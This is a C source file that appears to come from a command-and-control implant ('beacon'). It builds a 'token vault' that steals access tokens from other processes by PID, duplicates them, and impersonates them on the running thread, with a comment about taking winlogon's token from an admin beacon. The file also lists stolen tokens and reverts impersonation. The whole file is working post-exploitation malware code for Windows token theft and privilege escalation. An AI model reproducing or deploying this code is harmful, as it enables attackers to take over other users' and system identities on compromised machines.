#include "token.h"

#include "pic_api.h"
#include "tasks.h"

#include <string.h>
#include <windows.h>

/*
 * The vault: a fixed table of token-handle PAIRS (no eviction — stealing
 * into a full vault fails, matching the small-slot design) plus the
 * active-impersonation marker. Each slot holds a PRIMARY duplicate
 * (reporting; the type CreateProcessAsUserA wants) and an IMPERSONATION
 * duplicate — SetThreadToken rejects primary tokens with
 * ERROR_BAD_TOKEN_TYPE (1349), so every thread impersonation goes
 * through the impersonation handle. Singleton like the keylog session;
 * the beacon is effectively single-threaded, and SetThreadToken is
 * per-thread anyway.
 */

#define TOKEN_LABEL_MAX 64 /* operator label per slot (incl. NUL) */

typedef struct {
    HANDLE   tok;                          /* primary token; NULL = free slot */
    HANDLE   imp;                          /* impersonation duplicate (SetThreadToken) */
    uint32_t src_pid;                      /* stolen from (0 = the implant) */
    char     label[TOKEN_LABEL_MAX];       /* operator note (may be empty) */
} token_slot;

static token_slot g_vault[TOKEN_VAULT_SLOTS];
static int        g_active = 0; /* 1-based slot impersonated; 0 = none */

int token_vault_steal(uint32_t pid, const char *label, int *slot_out,
                      DWORD *err_out)
{
    if (err_out) {
        *err_out = 0;
    }
    if (!api.OpenProcessToken || !api.DuplicateTokenEx ||
        !api.GetCurrentProcess || !api.CloseHandle) {
        if (err_out) {
            *err_out = ERROR_CALL_NOT_IMPLEMENTED;
        }
        return -1;
    }

    int slot = 0; /* 1-based; 0 = not found */
    for (int i = 0; i < TOKEN_VAULT_SLOTS; i++) {
        if (!g_vault[i].tok) {
            slot = i + 1;
            break;
        }
    }
    if (!slot) {
        return -2; /* vault full */
    }

    HANDLE src = NULL;
    if (pid) {
        HANDLE hproc =
            api.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
        if (!hproc) {
            if (err_out) {
                *err_out = api.GetLastError();
            }
            return -1;
        }
        if (!api.OpenProcessToken(hproc, TOKEN_QUERY | TOKEN_DUPLICATE, &src)) {
            if (err_out) {
                *err_out = api.GetLastError();
            }
            api.CloseHandle(hproc);
            return -1;
        }
        api.CloseHandle(hproc);
    } else if (!api.OpenProcessToken(api.GetCurrentProcess(),
                                     TOKEN_QUERY | TOKEN_DUPLICATE, &src)) {
        if (err_out) {
            *err_out = api.GetLastError();
        }
        return -1;
    }

    HANDLE primary = NULL;
    if (!api.DuplicateTokenEx(src, TOKEN_ALL_ACCESS, NULL,
                              SecurityIdentification, TokenPrimary,
                              &primary)) {
        if (err_out) {
            *err_out = api.GetLastError();
        }
        api.CloseHandle(src);
        return -1;
    }
    api.CloseHandle(src);

    /* The impersonation duplicate SetThreadToken actually takes: a
     * primary token on the thread fails with ERROR_BAD_TOKEN_TYPE (1349,
     * e.g. stealing winlogon's token from an admin beacon). */
    HANDLE impersonation = NULL;
    if (!api.DuplicateTokenEx(primary, TOKEN_ALL_ACCESS, NULL,
                              SecurityImpersonation, TokenImpersonation,
                              &impersonation)) {
        if (err_out) {
            *err_out = api.GetLastError();
        }
        api.CloseHandle(primary);
        return -1;
    }

    token_slot *dst = &g_vault[slot - 1];
    dst->tok = primary;
    dst->imp = impersonation;
    dst->src_pid = pid;
    size_t n = 0;
    if (label) {
        while (label[n] && n < TOKEN_LABEL_MAX - 1) {
            dst->label[n] = label[n];
            n++;
        }
    }
    dst->label[n] = '\0';
    if (slot_out) {
        *slot_out = slot;
    }
    return 0;
}

int token_vault_impersonate(uint32_t slot, DWORD *err_out)
{
    if (err_out) {
        *err_out = 0;
    }
    if (slot < 1 || slot > (uint32_t)TOKEN_VAULT_SLOTS ||
        !g_vault[slot - 1].tok) {
        return -1;
    }
    if (!api.SetThreadToken) {
        if (err_out) {
            *err_out = ERROR_CALL_NOT_IMPLEMENTED;
        }
        return -2;
    }
    /* The impersonation duplicate — never the primary (1349). */
    if (!api.SetThreadToken(NULL, g_vault[slot - 1].imp)) {
        if (err_out) {
            *err_out = api.GetLastError();
        }
        return -2;
    }
    g_active = (int)slot;
    return 0;
}

int token_vault_restore(int *was_active)
{
    if (was_active) {
        *was_active = g_active != 0;
    }
    if (!api.SetThreadToken) {
        g_active = 0; /* nothing to revert with; the marker is cleared */
        return 0;
    }
    if (!api.SetThreadToken(NULL, NULL)) {
        /* The marker stays set: the thread STILL impersonates, and a
         * cleared marker would make the vault (and reapply) lie about
         * it. */
        return -1;
    }
    g_active = 0; /* clear only after a successful revert */
    return 0;
}

HANDLE token_vault_slot_token(uint32_t slot)
{
    return (slot >= 1 && slot <= (uint32_t)TOKEN_VAULT_SLOTS)
               ? g_vault[slot - 1].tok
               : NULL;
}

int token_vault_active(void)
{
    return g_active;
}

void token_vault_reapply(void)
{
    if (g_active >= 1 && g_active <= TOKEN_VAULT_SLOTS &&
        g_vault[g_active - 1].tok && api.SetThreadToken) {
        /* The impersonation duplicate — never the primary (1349). */
        api.SetThreadToken(NULL, g_vault[g_active - 1].imp);
    }
}

void token_vault_list(strbuf *sb)
{
    int used = 0;
    for (int i = 0; i < TOKEN_VAULT_SLOTS; i++) {
        if (g_vault[i].tok) {
            used++;
        }
    }
    sb_appendf(sb, "token vault (%d/%d slots used):\n", used,
               TOKEN_VAULT_SLOTS);

    /* "Which token am I running under?" — answered first: the vault slot
     * this thread impersonates, or the implant's own token when nothing
     * is. */
    if (g_active >= 1 && g_active <= TOKEN_VAULT_SLOTS &&
        g_vault[g_active - 1].tok) {
        const token_slot *cur = &g_vault[g_active - 1];
        char user[256] = "-";
        char integrity[24] = "-";
        token_user_name(cur->tok, user, sizeof(user));
        token_integrity_name(cur->tok, integrity, sizeof(integrity));
        sb_appendf(sb, "  current: slot %d %s (%s)", g_active, user,
                   integrity);
        if (cur->src_pid) {
            sb_appendf(sb, " from pid %lu", (unsigned long)cur->src_pid);
        } else {
            sb_appendf(sb, " from self");
        }
        sb_appendf(sb, " [impersonating]\n");
    } else {
        sb_appendf(sb,
                   "  current: the implant's own token (not impersonating)\n");
    }

    if (!used) {
        sb_appendf(sb, "  (empty - token steal [pid] [label])\n");
        return;
    }
    for (int i = 0; i < TOKEN_VAULT_SLOTS; i++) {
        if (!g_vault[i].tok) {
            continue;
        }
        const int slot = i + 1;
        char user[256] = "-";
        char integrity[24] = "-";
        token_user_name(g_vault[i].tok, user, sizeof(user));
        token_integrity_name(g_vault[i].tok, integrity, sizeof(integrity));
        sb_appendf(sb, " %d%s %-30s %-8s", slot, slot == g_active ? "*" : " ",
                   user, integrity);
        if (g_vault[i].src_pid) {
            sb_appendf(sb, " from pid %lu", (unsigned long)g_vault[i].src_pid);
        } else {
            sb_appendf(sb, " self");
        }
        if (g_vault[i].label[0]) {
            sb_appendf(sb, " \"%s\"", g_vault[i].label);
        }
        sb_appendf(sb, "\n");
    }
}
